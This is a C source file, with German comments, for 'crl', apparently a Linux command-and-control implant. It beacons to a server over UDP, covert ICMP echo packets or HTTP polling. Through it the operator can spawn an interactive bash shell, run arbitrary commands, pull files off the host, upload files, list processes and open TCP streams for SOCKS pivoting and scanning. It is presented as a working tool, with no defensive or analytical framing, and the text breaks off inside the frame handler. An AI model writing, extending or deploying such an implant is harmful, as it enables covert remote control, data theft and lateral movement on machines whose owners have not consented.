/*
 * crl — Courier-v2-Agent fuer Linux (Gegenstueck zu cr.exe)
 *
 *   crl <IP> [Port]      UDP
 *   crl -i <IP>          ICMP (root oder ping_group_range)
 *
 * Streams: OPEN/STREAM/CLOSE mit Stream-IDs. Kind 0 = pty, Kind 1 = tcp.
 * Der Server kann damit Shell, Pivot (SOCKS/Forward) und Scan treiben.
 */
#define _GNU_SOURCE
#include <arpa/inet.h>
#include <errno.h>
#include <fcntl.h>
#include <netdb.h>
#include <netinet/in.h>
#include <pthread.h>
#include <pwd.h>
#include <signal.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/select.h>
#include <sys/socket.h>
#include <sys/types.h>
#include <sys/utsname.h>
#include <sys/wait.h>
#include <termios.h>
#include <unistd.h>
#include <dirent.h>
#include <pty.h>

#define MAGIC0 'C'
#define MAGIC1 'R'
#define VERSION 2
enum { T_HELLO = 1, T_ACKHELLO, T_DATA, T_OUT, T_ACK, T_PING, T_PONG, T_BYE,
       T_OPEN, T_OPENOK, T_OPENERR, T_STREAM, T_CLOSE };
#define K_PTY 0
#define K_TCP 1
#define F_START 1
#define F_LAST 2
#define HDR_LEN 15
#define MAX_BODY 1200
#define FRAME_MAX (HDR_LEN + MAX_BODY)
#define RETRY_MS 300
#define MAX_TRIES 6
/* Webtransport ist traege (HTTP-RTT im Sekundenbereich): langsamer nachfassen. */
#define RETRY_MS_WEB 2000
#define MAX_TRIES_WEB 10
#define RETRY_NOW() (g_web_mode ? RETRY_MS_WEB : RETRY_MS)
#define TRIES_NOW() (g_web_mode ? MAX_TRIES_WEB : MAX_TRIES)
#define PING_MS 1500
#define DEAD_MS 12000
#define HELLO_MS 2000
#define HELLO_TRIES 60
#define HELLO_TRIES_WEB 300
#define HELLO_LIMIT() (g_web_mode ? HELLO_TRIES_WEB : HELLO_TRIES)
#define OB_SIZE 8
#define OB_MAX 64
#define OB_LIMIT() (g_web_mode ? OB_MAX : OB_SIZE)
#define MAX_SID 64
#define RING 65536

static int g_sock = -1;            /* udp */
static int g_icmp = -1;            /* raw icmp */
static int g_icmp_mode;
static int g_web_mode;
static int g_dbg;
static char g_web_host[256];
static unsigned short g_web_port = 80;
static char g_web_path[512];
static char g_web_key[80];
static char g_web_sid[16];
static unsigned char g_wbuf[32768];
static int g_wlen;
static struct sockaddr_in g_peer;
static unsigned char g_cid[4], g_token[4];
static unsigned short g_seq, g_expect;

/* Reorder-Puffer: ueber langsame Transporte kommen Frames auch mal vorauseilend. */
#define RXQ_SLOTS 16
static unsigned char g_rxq[RXQ_SLOTS][FRAME_MAX];
static unsigned short g_rxq_len[RXQ_SLOTS];
static unsigned short g_rxq_seq[RXQ_SLOTS];
static int g_connected, g_die;
static unsigned long g_last_pong, g_next_hello, g_next_ping, g_sleep_until;

static struct stream *g_streams[MAX_SID + 1];

struct slot {
    unsigned char data[FRAME_MAX];
    int len;
    unsigned short seq;
    int tries;
    unsigned long due;
    int sent;
};
static struct slot g_ob[OB_MAX];
static int g_ob_count;

struct stream {
    int id, kind, fd, run, eof;
    pthread_t th;
    unsigned char ring[RING];
    int head, tail, len;
    pthread_mutex_t lk;
};

static unsigned long now_ms(void)
{
    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    return (unsigned long)ts.tv_sec * 1000u + (unsigned long)ts.tv_nsec / 1000000u;
}

static unsigned int fnv32(unsigned int h, const void *p, int n)
{
    const unsigned char *b = p;
    while (n-- > 0) h = (h ^ *b++) * 0x01000193u;
    return h;
}

static unsigned long long fnv64(const void *p, int n)
{
    const unsigned char *b = p;
    unsigned long long h = 0xCBF29CE484222325ull;
    while (n-- > 0) h = (h ^ *b++) * 0x100000001B3ull;
    return h;
}

/* ---------- Ausgangspuffer ---------- */
static int q_push(const unsigned char *frame, int len, unsigned short seq)
{
    struct slot *s;
    if (g_ob_count >= OB_LIMIT())
        return 0;
    s = &g_ob[g_ob_count];
    memcpy(s->data, frame, len);
    s->len = len;
    s->seq = seq;
    s->tries = 0;
    s->due = now_ms();
    s->sent = 0;
    g_ob_count++;
    return 1;
}

static void q_shift(void)
{
    if (!g_ob_count)
        return;
    memmove(&g_ob[0], &g_ob[1], sizeof(struct slot) * (g_ob_count - 1));
    g_ob_count--;
}

static void q_ack(unsigned short ack)
{
    while (g_ob_count && (short)(g_ob[0].seq - ack) < 0)
        q_shift();
}

static int frame_make(unsigned char *out, unsigned char type, unsigned char sid,
                      unsigned char flags, unsigned short seq, unsigned short ack,
                      const void *body, int len)
{
    unsigned char tb[6];
    unsigned int tag;

    out[0] = MAGIC0;
    out[1] = MAGIC1;
    out[2] = type;
    out[3] = sid;
    out[4] = flags;
    out[5] = (unsigned char)(seq >> 8);
    out[6] = (unsigned char)seq;
    out[7] = (unsigned char)(ack >> 8);
    out[8] = (unsigned char)ack;
    out[13] = (unsigned char)(len >> 8);
    out[14] = (unsigned char)len;
    memcpy(tb, g_token, 4);
    tb[4] = out[5];
    tb[5] = out[6];
    tag = fnv32(0x811C9DC5u, tb, 6);
    out[9] = (unsigned char)(tag >> 24);
    out[10] = (unsigned char)(tag >> 16);
    out[11] = (unsigned char)(tag >> 8);
    out[12] = (unsigned char)tag;
    if (len)
        memcpy(out + HDR_LEN, body, len);
    return HDR_LEN + len;
}

static int q_frame(unsigned char type, unsigned char sid, unsigned char flags,
                   const void *body, int len)
{
    unsigned char buf[FRAME_MAX];
    unsigned short seq = 0;

    if (len < 0 || len > MAX_BODY)
        return 0;
    if (type != T_HELLO) {
        seq = g_seq;
        g_seq = (unsigned short)(g_seq + 1);
        if (!g_seq)
            g_seq = 1;
    }
    return q_push(buf, frame_make(buf, type, sid, flags, seq, g_expect, body, len), seq);
}

static void t_send(const unsigned char *buf, int len)
{
    if (g_web_mode) {
        if (g_wlen + len <= (int)sizeof(g_wbuf)) {
            memcpy(g_wbuf + g_wlen, buf, (size_t)len);
            g_wlen += len;
        }
        return;
    }
    if (g_icmp_mode) {
        unsigned char pkt[8 + 1400];
        unsigned short sum;
        int n, i;

        if (len > 1400)
            len = 1400;

        pkt[0] = 8;                            /* Echo Request an den Server */
        pkt[1] = 0;
        pkt[2] = pkt[3] = 0;
        pkt[4] = 0x43;                         /* ident */
        pkt[5] = 0x52;
        pkt[6] = pkt[7] = 0;
        memcpy(pkt + 8, buf, len);
        n = len + 8;
        for (i = 0, sum = 0; i + 1 < n; i += 2)
            sum += (unsigned short)(pkt[i] << 8 | pkt[i + 1]);
        sum = (sum & 0xFFFF) + (sum >> 16);
        sum = (sum & 0xFFFF) + (sum >> 16);
        pkt[2] = (unsigned char)(~sum >> 8);
        pkt[3] = (unsigned char)~sum;
        sendto(g_icmp, pkt, n, 0, (struct sockaddr *)&g_peer, sizeof(g_peer));
        return;
    }
    send(g_sock, buf, len, MSG_DONTWAIT);
}

static void q_transmit(void)
{
    int i;
    unsigned char train[1400];
    int tlen = 0;

    if (g_icmp_mode) {
        for (i = 0; i < OB_LIMIT() && g_ob_count; i++) {
            struct slot *s = &g_ob[0];
            if (s->sent && s->due > now_ms())
                break;
            if (s->sent && s->tries >= TRIES_NOW()) {
                q_shift();
                continue;
            }
            if (tlen + s->len > (int)sizeof(train))
                break;
            memcpy(train + tlen, s->data, s->len);
            tlen += s->len;
            s->tries++;
            s->due = now_ms() + RETRY_NOW();
            s->sent = 1;
            q_shift();
        }
        if (tlen)
            t_send(train, tlen);
        return;
    }

    for (i = 0; i < OB_LIMIT() && g_ob_count; i++) {
        struct slot *s = &g_ob[0];
        if (s->sent && s->due > now_ms())
            break;
        if (s->sent && s->tries >= TRIES_NOW()) {
            q_shift();
            continue;
        }
        s->tries++;
        s->due = now_ms() + RETRY_NOW();
        s->sent = 1;
        t_send(s->data, s->len);
    }
}

/* ACKs laufen unsequenziert (seq 0) direkt raus */
static void send_ack(void)
{
    unsigned char f[FRAME_MAX];
    int n = frame_make(f, T_ACK, 0, 0, 0, g_expect, NULL, 0);
    t_send(f, n);
}
static int g_busy;                                  /* gerade in dispatch() */
static char g_pend[8][4096];
static int g_pend_n;

static void pump_rx_once(void);
static void handle(unsigned char *f, int n);

/* Frame fuer spaetere Verarbeitung puffern (heil t Reihenfolge). */
static void rxq_put(const unsigned char *f, int n)
{
    int i, slot = -1;
    unsigned short seq = (unsigned short)((f[5] << 8) | f[6]);

    if (n > FRAME_MAX)
        return;
    for (i = 0; i < RXQ_SLOTS; i++) {
        if (g_rxq_len[i] && g_rxq_seq[i] == seq)
            return;                       /* schon gepuffert */
        if (!g_rxq_len[i] && slot < 0)
            slot = i;
    }
    if (slot < 0)
        return;
    memcpy(g_rxq[slot], f, (size_t)n);
    g_rxq_len[slot] = (unsigned short)n;
    g_rxq_seq[slot] = seq;
}

/* Gepufferte Frames nachziehen, solange sie in die Sequenz passen. */
static void rxq_drain(void)
{
    int i, again = 1;

    while (again) {
        again = 0;
        for (i = 0; i < RXQ_SLOTS; i++) {
            unsigned char tmp[FRAME_MAX];
            int n;

            if (!g_rxq_len[i] || g_rxq_seq[i] != g_expect)
                continue;
            n = g_rxq_len[i];
            memcpy(tmp, g_rxq[i], (size_t)n);
            g_rxq_len[i] = 0;
            handle(tmp, n);
            again = 1;
            break;
        }
    }
}

/* ---------- HTTP-Proxy (Web-Modus) ---------- */
static int url_parse(const char *url)
{
    const char *p = url, *slash;
    char *colon;

    if (strncmp(p, "http://", 7) != 0)
        return 0;
    p += 7;
    slash = strchr(p, '/');
    if (!slash)
        return 0;
    if ((size_t)(slash - p) >= sizeof(g_web_host))
        return 0;
    memcpy(g_web_host, p, (size_t)(slash - p));
    g_web_host[slash - p] = 0;
    colon = strchr(g_web_host, ':');
    if (colon) {
        *colon++ = 0;
        g_web_port = (unsigned short)atoi(colon);
    }
    snprintf(g_web_path, sizeof(g_web_path), "%s", slash);
    return 1;
}

/* Ein HTTP-Gespaench. Gibt Body-Laenge zurueck oder -1. */
/* Chunked-Transfer dekodieren (in-place). Gibt die neue Laenge zurueck. */
static int dechunk(unsigned char *b, int n)
{
    int in = 0, out = 0;

    while (in < n) {
        int v = 0, digits = 0;

        while (in < n) {
            int c = b[in], d;
            if (c >= '0' && c <= '9') d = c - '0';
            else if (c >= 'a' && c <= 'f') d = c - 'a' + 10;
            else if (c >= 'A' && c <= 'F') d = c - 'A' + 10;
            else break;
            v = v * 16 + d;
            in++;
            digits++;
        }
        while (in < n && b[in] != '\n') in++;   /* Chunk-Extensions/Rest */
        if (in < n) in++;
        if (!digits || v <= 0) break;           /* Endchunk oder Unsinn */
        if (in + v > n) v = n - in;
        memmove(b + out, b + in, (size_t)v);
        out += v;
        in += v;
        if (in < n && b[in] == '\r') in++;
        if (in < n && b[in] == '\n') in++;
    }
    return out;
}

/* Sagt der Header "Transfer-Encoding: chunked"? (case-insensitiv) */
static int hdr_chunked(const char *h)
{
    static const char pat[] = "transfer-encoding:";
    int i, j;

    for (i = 0; h[i]; i++) {
        for (j = 0; pat[j]; j++) {
            int c = (unsigned char)h[i + j];
            if (c >= 'A' && c <= 'Z') c += 32;
            if (c != pat[j]) break;
        }
        if (!pat[j]) {
            const char *p = h + i + j;
            while (*p == ' ' || *p == '\t') p++;
            if ((p[0] == 'c' || p[0] == 'C') && (p[1] == 'h' || p[1] == 'H'))
                return 1;
        }
    }
    return 0;
}

static int http_call(const char *method, const char *query,
                     const unsigned char *body, int blen,
                     unsigned char *resp, int cap)
{
    struct sockaddr_in sa;
    struct timeval tv;
    char req[1024];
    int fd, n, hl, total = 0, chunked = 0;
    unsigned char buf[2048];

    fd = socket(AF_INET, SOCK_STREAM, 0);
    if (fd < 0)
        return -1;
    memset(&sa, 0, sizeof(sa));
    sa.sin_family = AF_INET;
    sa.sin_port = htons(g_web_port);
    if (inet_aton(g_web_host, &sa.sin_addr) != 1) {
        struct addrinfo hints, *res = NULL;
        memset(&hints, 0, sizeof(hints));
        hints.ai_family = AF_INET;
        hints.ai_socktype = SOCK_STREAM;
        if (getaddrinfo(g_web_host, NULL, &hints, &res) != 0 || !res) {
            close(fd);
            return -1;
        }
        sa.sin_addr = ((struct sockaddr_in *)res->ai_addr)->sin_addr;
        freeaddrinfo(res);
    }
    tv.tv_sec = 8;
    tv.tv_usec = 0;
    setsockopt(fd, SOL_SOCKET, SO_RCVTIMEO, &tv, sizeof(tv));
    setsockopt(fd, SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
    if (connect(fd, (struct sockaddr *)&sa, sizeof(sa)) != 0) {
        close(fd);
        return -1;
    }
    n = snprintf(req, sizeof(req),
                 "%s %s%s HTTP/1.0\r\nHost: %s\r\nUser-Agent: cr\r\n"
                 "Connection: close\r\nContent-Length: %d\r\n\r\n",
                 method, g_web_path, query, g_web_host, blen);
    if (send(fd, req, (size_t)n, 0) != n) {
        close(fd);
        return -1;
    }
    if (blen > 0 && send(fd, body, (size_t)blen, 0) != blen) {
        close(fd);
        return -1;
    }
    /* Header bis \r\n\r\n ueberspringen, dabei fuer chunked-Erkennung mitschreiben */
    {
        static const char end[] = "\r\n\r\n";
        char hdr[2048];
        int hit = 0, hi = 0;

        hl = 0;
        while (hit < 4) {
            n = (int)recv(fd, buf, 1, 0);
            if (n <= 0) {
                close(fd);
                return -1;
            }
            if (hi < (int)sizeof(hdr) - 1)
                hdr[hi++] = (char)buf[0];
            hit = (buf[0] == end[hit]) ? hit + 1 : (buf[0] == end[0] ? 1 : 0);
            if (++hl > 4096) {
                close(fd);
                return -1;
            }
        }
        hdr[hi] = '\0';
        chunked = hdr_chunked(hdr);
    }
    for (;;) {
        n = (int)recv(fd, buf, sizeof(buf), 0);
        if (n <= 0)
            break;
        if (total + n > cap)
            n = cap - total;
        memcpy(resp + total, buf, (size_t)n);
        total += n;
        if (total >= cap)
            break;
    }
    close(fd);
    if (chunked)
        total = dechunk(resp, total);
    return total;
}

static void web_flush(void)
{
    char query[256];
    unsigned char scratch[512];
    int n;

    if (!g_wlen)
        return;
    if (g_dbg)
        fprintf(stderr, "flush %d\n", g_wlen);
    snprintf(query, sizeof(query), "?a=push&k=%s&sid=%s&dir=up", g_web_key, g_web_sid);
    n = http_call("POST", query, g_wbuf, g_wlen, scratch, sizeof(scratch));
    if (n >= 0)
        g_wlen = 0;
}

static int web_poll(void)
{
    unsigned char resp[16384];
    char query[256];
    int n, off = 0;

    snprintf(query, sizeof(query), "?a=pull&k=%s&sid=%s&dir=down&t=1", g_web_key, g_web_sid);
    n = http_call("GET", query, NULL, 0, resp, sizeof(resp));
    if (g_dbg)
        fprintf(stderr, "poll n=%d\n", n);
    while (off + HDR_LEN <= n) {
        int fl = (resp[off + 13] << 8) | resp[off + 14];
        if (off + HDR_LEN + fl > n)
            break;
        handle(resp + off, HDR_LEN + fl);
        off += HDR_LEN + fl;
    }
    return n;
}

/* ---------- Ausgabe ---------- */
static void wait_slot(void)
{
    int guard = 0;
    while (g_ob_count >= OB_LIMIT() && guard++ < 4000) {
        fd_set rf;
        struct timeval tv = { 0, 2000 };
        int fd = g_icmp_mode ? g_icmp : g_sock;
        int rc;

        if (g_web_mode) {
            int pr;
            web_poll();
            web_flush();
            pr = web_poll();
            if (pr < 0)
                usleep(250000);            /* Webspace weg (503): nicht heizen */
            continue;
        }
        FD_ZERO(&rf);
        if (fd >= 0)
            FD_SET(fd, &rf);
        rc = select(fd + 1, &rf, NULL, NULL, &tv);
        if (rc > 0)
            pump_rx_once();
        q_transmit();
    }
    if (g_ob_count >= OB_LIMIT())
        q_shift();
}

static void out_write(const unsigned char *buf, int len, int sid, int first)
{
    int off = 0;
    while (len > 0) {
        int chunk = len > 1000 ? 1000 : len;
        wait_slot();
        q_frame(T_OUT, (unsigned char)sid, (first && !off) ? F_START : 0, buf + off, chunk);
        off += chunk;
        len -= chunk;
        buf += chunk;
    }
}

static void out_str(const char *s, int sid)
{
    out_write((const unsigned char *)s, (int)strlen(s), sid, 1);
}

/* ---------- Streams ---------- */
static void ring_put(struct stream *st, const unsigned char *src, int n)
{
    int done = 0;
    pthread_mutex_lock(&st->lk);
    while (done < n && st->len < RING) {
        st->ring[st->head] = src[done++];
        st->head = (st->head + 1) % RING;
        st->len++;
    }
    pthread_mutex_unlock(&st->lk);
}

static int ring_get(struct stream *st, unsigned char *dst, int cap)
{
    int done = 0;
    pthread_mutex_lock(&st->lk);
    while (done < cap && st->len > 0) {
        dst[done++] = st->ring[st->tail];
        st->tail = (st->tail + 1) % RING;
        st->len--;
    }
    pthread_mutex_unlock(&st->lk);
    return done;
}

static void *stream_reader(void *arg)
{
    struct stream *st = arg;
    unsigned char buf[2048];
    ssize_t n;

    while (st->run) {
        n = read(st->fd, buf, sizeof(buf));
        if (n > 0) {
            ring_put(st, buf, (int)n);
            continue;
        }
        if (n < 0 && (errno == EAGAIN || errno == EWOULDBLOCK)) {
            usleep(3000);
            continue;
        }
        break;
    }
    st->eof = 1;
    return NULL;
}

static void stream_stop(struct stream *st)
{
    if (!st || !st->run)
        return;
    st->run = 0;
    pthread_join(st->th, NULL);
    if (st->fd >= 0) {
        close(st->fd);
        st->fd = -1;
    }
}

static struct stream *stream_new(int id, int kind, int fd)
{
    struct stream *st = calloc(1, sizeof(*st));
    if (!st)
        return NULL;
    st->id = id;
    st->kind = kind;
    st->fd = fd;
    st->run = 1;
    pthread_mutex_init(&st->lk, NULL);
    if (pthread_create(&st->th, NULL, stream_reader, st) != 0) {
        free(st);
        return NULL;
    }
    return st;
}

static int tcp_connect(const char *target)
{
    char host[256], *colon;
    struct addrinfo hints, *res = NULL, *cur;
    int fd = -1;

    snprintf(host, sizeof(host), "%s", target);
    colon = strrchr(host, ':');
    if (!colon)
        return -1;
    *colon++ = 0;

    memset(&hints, 0, sizeof(hints));
    hints.ai_family = AF_INET;
    hints.ai_socktype = SOCK_STREAM;
    if (getaddrinfo(host, colon, &hints, &res) != 0)
        return -1;
    for (cur = res; cur; cur = cur->ai_next) {
        fd = socket(cur->ai_family, cur->ai_socktype | SOCK_NONBLOCK, 0);
        if (fd < 0)
            continue;
        if (connect(fd, cur->ai_addr, cur->ai_addrlen) == 0)
            break;
        if (errno == EINPROGRESS) {
            fd_set wf;
            struct timeval tv = { 4, 0 };
            int err = 0;
            socklen_t el = sizeof(err);
            FD_ZERO(&wf);
            FD_SET(fd, &wf);
            if (select(fd + 1, NULL, &wf, NULL, &tv) > 0 &&
                getsockopt(fd, SOL_SOCKET, SO_ERROR, &err, &el) == 0 && !err)
                break;
        }
        close(fd);
        fd = -1;
    }
    freeaddrinfo(res);
    return fd;
}

static void do_open(unsigned char sid, unsigned char kind, const char *target)
{
    int fd = -1;
    pid_t pid;
    struct stream *st;
    struct winsize ws = { 40, 140, 0, 0 };

    if (sid < 1 || sid > MAX_SID || g_streams[sid]) {
        q_frame(T_OPENERR, sid, 0, "sid belegt", 10);
        return;
    }
    if (kind == K_PTY) {
        setenv("TERM", "xterm-256color", 1);
        pid = forkpty(&fd, NULL, NULL, &ws);
        if (pid == 0) {
            char *argv[] = { "/bin/bash", "-i", NULL };
            execvp(argv[0], argv);
            _exit(127);
        }
        if (pid < 0) {
            q_frame(T_OPENERR, sid, 0, "pty fehlgeschlagen", 17);
            return;
        }
        fcntl(fd, F_SETFL, O_NONBLOCK);
    } else {
        fd = tcp_connect(target);
        if (fd < 0) {
            q_frame(T_OPENERR, sid, 0, "connect fehlgeschlagen", 21);
            return;
        }
        fcntl(fd, F_SETFL, O_NONBLOCK);
    }
    st = stream_new(sid, kind, fd);
    if (!st) {
        close(fd);
        q_frame(T_OPENERR, sid, 0, "thread fehlgeschlagen", 20);
        return;
    }
    g_streams[sid] = st;
    q_frame(T_OPENOK, sid, 0, NULL, 0);
}

static void stream_close(unsigned char sid)
{
    struct stream *st = (sid <= MAX_SID) ? g_streams[sid] : NULL;
    if (!st)
        return;
    g_streams[sid] = NULL;
    stream_stop(st);
    free(st);
}


/* ---------- Verbs ---------- */
static int g_put_fd = -1;
static char g_put_name[512], g_put_tmp[520];
static unsigned long long g_put_size, g_put_got, g_put_hash, g_put_calc;

static unsigned long long fnv64_update(unsigned long long h, const void *p, int n)
{
    const unsigned char *b = p;
    while (n-- > 0) h = (h ^ *b++) * 0x100000001B3ull;
    return h;
}

static void cmd_pwd(void)
{
    char buf[4096];
    if (getcwd(buf, sizeof(buf)))
        out_str(buf, 0);
    out_str("\r\n", 0);
}

static void cmd_cd(const char *path)
{
    if (!*path)
        path = getenv("HOME");
    if (path && chdir(path) == 0)
        cmd_pwd();
    else
        out_str("cd: Pfad nicht gefunden\r\n", 0);
}

static void cmd_ls(const char *path)
{
    DIR *d;
    struct dirent *de;
    char line[1024];

    if (!*path)
        path = ".";
    d = opendir(path);
    if (!d) {
        out_str("ls: nicht lesbar\r\n", 0);
        return;
    }
    while ((de = readdir(d))) {
        if (!strcmp(de->d_name, ".") || !strcmp(de->d_name, ".."))
            continue;
        snprintf(line, sizeof(line), "%s\r\n", de->d_name);
        out_str(line, 0);
    }
    closedir(d);
    out_str("\r\n", 0);
}

static void out_blob(const unsigned char *b, int len)
{
    int off = 0;
    while (len > 0) {
        int chunk = len > 1000 ? 1000 : len;
        unsigned char flags = (unsigned char)((off == 0 ? F_START : 0) |
                                              (chunk >= len ? F_LAST : 0));
        wait_slot();
        q_frame(T_OUT, 0, flags, b + off, chunk);
        off += chunk;
        len -= chunk;
    }
}

static void cmd_cat(const char *path)
{
    FILE *f;
    unsigned char *data;
    long sz, got;
    const char *base = strrchr(path, '/');
    char meta[600];

    base = base ? base + 1 : path;
    f = fopen(path, "rb");
    if (!f) {
        out_str("cat: Datei nicht lesbar\r\n", 0);
        return;
    }
    fseek(f, 0, SEEK_END);
    sz = ftell(f);
    fseek(f, 0, SEEK_SET);
    if (sz < 0 || sz > (64L << 20)) {
        fclose(f);
        out_str("cat: zu gross (>64 MB)\r\n", 0);
        return;
    }
    data = malloc((size_t)sz + 1);
    if (!data) {
        fclose(f);
        out_str("cat: kein Speicher\r\n", 0);
        return;
    }
    got = (long)fread(data, 1, (size_t)sz, f);
    fclose(f);
    snprintf(meta, sizeof(meta), "XFER-OUT %s %ld %016llx", base, got,
             fnv64(data, (int)got));
    out_str(meta, 0);
    out_blob(data, (int)got);
    if (!got) {
        wait_slot();
        q_frame(T_OUT, 0, F_START | F_LAST, "", 0);
    }
    free(data);
}
static void cmd_put(const char *args)
{
    char name[512], hash[32], msg[600];

    if (sscanf(args, "%511s %llu %31s", name, &g_put_size, hash) != 3) {
        out_str("put: Syntax\r\n", 0);
        return;
    }
    if (g_put_fd >= 0)
        close(g_put_fd);
    snprintf(g_put_name, sizeof(g_put_name), "%s", name);
    snprintf(g_put_tmp, sizeof(g_put_tmp), "%s.crpart", name);
    g_put_fd = open(g_put_tmp, O_WRONLY | O_CREAT | O_TRUNC, 0644);
    if (g_put_fd < 0) {
        out_str("put: nicht schreibbar\r\n", 0);
        return;
    }
    g_put_hash = strtoull(hash, NULL, 16);
    g_put_got = 0;
    g_put_calc = 0xCBF29CE484222325ull;
    snprintf(msg, sizeof(msg), "XFER-IN %s %llu %s\r\n", name, g_put_size, hash);
    out_str(msg, 0);
}

static void put_data(const unsigned char *b, int n, int last)
{
    ssize_t w = write(g_put_fd, b, (size_t)n);
    char calc[32], msg[600];

    if (w > 0) {
        g_put_got += (unsigned long long)w;
        g_put_calc = fnv64_update(g_put_calc, b, (int)w);
    }
    if (!last)
        return;
    close(g_put_fd);
    g_put_fd = -1;
    snprintf(calc, sizeof(calc), "%016llx", g_put_calc);
    snprintf(msg, sizeof(msg), "%016llx", g_put_hash);
    if (g_put_got == g_put_size && !strcmp(calc, msg)) {
        rename(g_put_tmp, g_put_name);
        snprintf(msg, sizeof(msg), "put OK: %s (%llu B)\r\n", g_put_name, g_put_got);
    } else {
        unlink(g_put_tmp);
        snprintf(msg, sizeof(msg), "put FEHLER: %s\r\n", g_put_name);
    }
    out_str(msg, 0);
}

static void cmd_exec(const char *c)
{
    FILE *p;
    char buf[1000], line[8192];

    snprintf(line, sizeof(line), "%s 2>&1", c);
    if (g_dbg) fprintf(stderr, "exec: %s\n", line);
    p = popen(line, "r");
    if (g_dbg) fprintf(stderr, "exec: popen %p\n", (void *)p);
    if (!p) {
        out_str("exec: Start fehlgeschlagen\r\n", 0);
        return;
    }
    while (fgets(buf, sizeof(buf), p)) {
        if (g_dbg) fprintf(stderr, "exec: got %u\n", (unsigned)strlen(buf));
        out_str(buf, 0);
    }
    pclose(p);
    out_str("\r\n", 0);
}

static void cmd_whoami(void)
{
    char host[256], line[600];
    struct passwd *pw = getpwuid(getuid());

    gethostname(host, sizeof(host));
    snprintf(line, sizeof(line), "%s@%s\r\n", pw ? pw->pw_name : "?", host);
    out_str(line, 0);
}

static void cmd_ps(void)
{
    DIR *d = opendir("/proc");
    struct dirent *de;
    char line[600], path[300], comm[256];
    FILE *f;

    if (!d)
        return;
    while ((de = readdir(d))) {
        if (de->d_name[0] < '0' || de->d_name[0] > '9')
            continue;
        snprintf(path, sizeof(path), "/proc/%s/comm", de->d_name);
        f = fopen(path, "r");
        if (!f)
            continue;
        if (fgets(comm, sizeof(comm), f)) {
            comm[strcspn(comm, "\n")] = 0;
            snprintf(line, sizeof(line), "%8s  %s\r\n", de->d_name, comm);
            out_str(line, 0);
        }
        fclose(f);
    }
    closedir(d);
    out_str("\r\n", 0);
}

static void dispatch(char *line)
{
    char full[8192], *verb = line, *arg;

    if (g_dbg) fprintf(stderr, "DISPATCH[%s]\n", line);

    while (*verb == ' ')
        verb++;
    if (!*verb)
        return;
    arg = strchr(verb, ' ');
    if (arg) {
        *arg++ = 0;
        while (*arg == ' ')
            arg++;
    } else {
        arg = verb + strlen(verb);
    }

    if (!strcmp(verb, "pwd")) cmd_pwd();
    else if (!strcmp(verb, "cd")) cmd_cd(arg);
    else if (!strcmp(verb, "ls") || !strcmp(verb, "dir")) cmd_ls(arg);
    else if (!strcmp(verb, "cat") || !strcmp(verb, "get")) cmd_cat(arg);
    else if (!strcmp(verb, "put")) cmd_put(arg);
    else if (!strcmp(verb, "whoami")) cmd_whoami();
    else if (!strcmp(verb, "ps")) cmd_ps();
    else if (!strcmp(verb, "sleep")) {
        g_sleep_until = now_ms() + (unsigned long)atoi(arg) * 1000;
        out_str("...\r\n", 0);
    } else if (!strcmp(verb, "die") || !strcmp(verb, "bye")) {
        q_frame(T_BYE, 0, 0, NULL, 0);
        g_die = 1;
    } else if (!strcmp(verb, "x") || !strcmp(verb, "!") || !strcmp(verb, "exec")) {
        cmd_exec(arg);
    } else {
        snprintf(full, sizeof(full), "%s %s", verb, arg);
        cmd_exec(full);
    }
}


/* ---------- Frames ---------- */
static void handle(unsigned char *f, int n)
{
    unsigned char type, sid, flags, tb[6];
    unsigned short seq, ack, len;
    unsigned int tag;

    if (n < HDR_LEN || f[0] != MAGIC0 || f[1] != MAGIC1)
        return;
    type = f[2];
    sid = f[3];
    flags = f[4];
    seq = (unsigned short)(f[5] << 8 | f[6]);
    ack = (unsigned short)(f[7] << 8 | f[8]);
    len = (unsigned short)(f[13] << 8 | f[14]);
    if (n < HDR_LEN + (int)len)
        return;

    if (type != T_HELLO && type != T_ACKHELLO) {
        memcpy(tb, g_token, 4);
        tb[4] = f[5];
        tb[5] = f[6];
        tag = fnv32(0x811C9DC5u, tb, 6);
        {
            unsigned int rtag = ((unsigned)f[9] << 24) | ((unsigned)f[10] << 16) |
                                ((unsigned)f[11] << 8) | f[12];
            if (tag != rtag) {
                if (g_dbg) fprintf(stderr, "TAG-DROP type=%d seq=%u\n", type, seq);
                fprintf(stderr, "drop: tag %08x != %08x type=%d len=%u\n",
                        tag, rtag, type, len);
                return;
            }
        }
    }
    if (type == T_ACKHELLO) {
        memcpy(g_token, f + HDR_LEN, len >= 4 ? 4 : len);
        g_connected = 1;
        g_last_pong = now_ms();
        g_seq = 1;
        g_expect = (unsigned short)(seq + 1);
        if (!g_expect)
            g_expect = 1;
        g_ob_count = 0;
        memset(g_rxq_len, 0, sizeof(g_rxq_len));
        send_ack();
        return;
    }
    if (!g_connected) {
        return;
    }
    if (ack)
        q_ack(ack);
    if (seq == 0 && type == T_ACK)
        return;
    if (seq != g_expect) {
        if (g_dbg) fprintf(stderr, "SEQ-DROP type=%d seq=%u exp=%u\n", type, seq, g_expect);
        if ((short)(seq - g_expect) > 0) {
            rxq_put(f, n);
            return;
        }
        send_ack();
        return;
    }
    g_expect = (unsigned short)(g_expect + 1);
    if (!g_expect)
        g_expect = 1;
    send_ack();
    if (g_dbg) fprintf(stderr, "OK type=%d seq=%u len=%u\n", type, seq, len);

    switch (type) {
    case T_PING:
        g_last_pong = now_ms();
        q_frame(T_PONG, 0, 0, NULL, 0);
        break;
    case T_PONG:
        g_last_pong = now_ms();
        break;
    case T_BYE:
        g_die = 1;
        break;
    case T_OPEN:
        if (len < 1) {
            q_frame(T_OPENERR, sid, 0, "leer", 4);
            break;
        }
        {
            char target[256] = "";
            int tl = len - 1 > 255 ? 255 : len - 1;
            memcpy(target, f + HDR_LEN + 1, (size_t)tl);
            target[tl] = 0;
            do_open(sid, f[HDR_LEN], target);
        }
        break;
    case T_STREAM:
        if (sid >= 1 && sid <= MAX_SID && g_streams[sid]) {
            int off = 0;
            while (off < (int)len) {
                ssize_t w = write(g_streams[sid]->fd, f + HDR_LEN + off,
                                  (size_t)len - off);
                if (w > 0) {
                    off += (int)w;
                    continue;
                }
                if (w < 0 && (errno == EAGAIN || errno == EWOULDBLOCK))
                    usleep(1000);
                else
                    break;
            }
        }
        break;
    case T_CLOSE:
        stream_close(sid);
        break;
    case T_DATA:
        if (g_put_fd >= 0) {
            put_data(f + HDR_LEN, len, flags & F_LAST);
        } else {
            static char line[4096];
